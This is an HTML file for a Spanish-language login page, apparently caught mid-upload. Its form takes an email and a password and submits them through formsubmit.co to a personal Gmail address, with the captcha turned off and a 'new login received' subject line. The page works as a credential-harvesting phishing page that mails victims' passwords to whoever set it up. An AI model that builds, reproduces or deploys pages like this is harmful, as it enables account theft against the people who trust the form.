[Uploading index.ht
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <title>Inicio de Sesión</title>
  <style>
    body {
      font-family: sans-serif;
      background: #f0f2f5;
      display: flex;
      justify-content: center;
      align-items: center;
      height: 100vh;
    }

    .form-container {
      background: white;
      padding: 20px;
      border-radius: 10px;
      box-shadow: 0 0 10px rgba(0,0,0,0.2);
      width: 300px;
    }

    input, button {
      width: 100%;
      padding: 10px;
      margin-top: 10px;
      border-radius: 5px;
      border: 1px solid #ccc;
    }

    button {
      background-color: #28a745;
      color: white;
      border: none;
    }

    button:hover {
      background-color: #218838;
    }
  </style>
</head>
<body>
  <form class="form-container" action="https://formsubmit.co/najarsamuel186@gmail.com" method="POST">
    <h2>Iniciar Sesión</h2>
    <input type="email" name="email" placeholder="Correo electrónico" required>
    <input type="password" name="password" placeholder="Contraseña" required>
    
    <input type="hidden" name="_captcha" value="false">
    <input type="hidden" name="_subject" value="Nuevo inicio de sesión recibido">
    <input type="hidden" name="_template" value="table">

    <button type="submit">Entrar</button>
  </form>
</body>
</html>
ml…]()
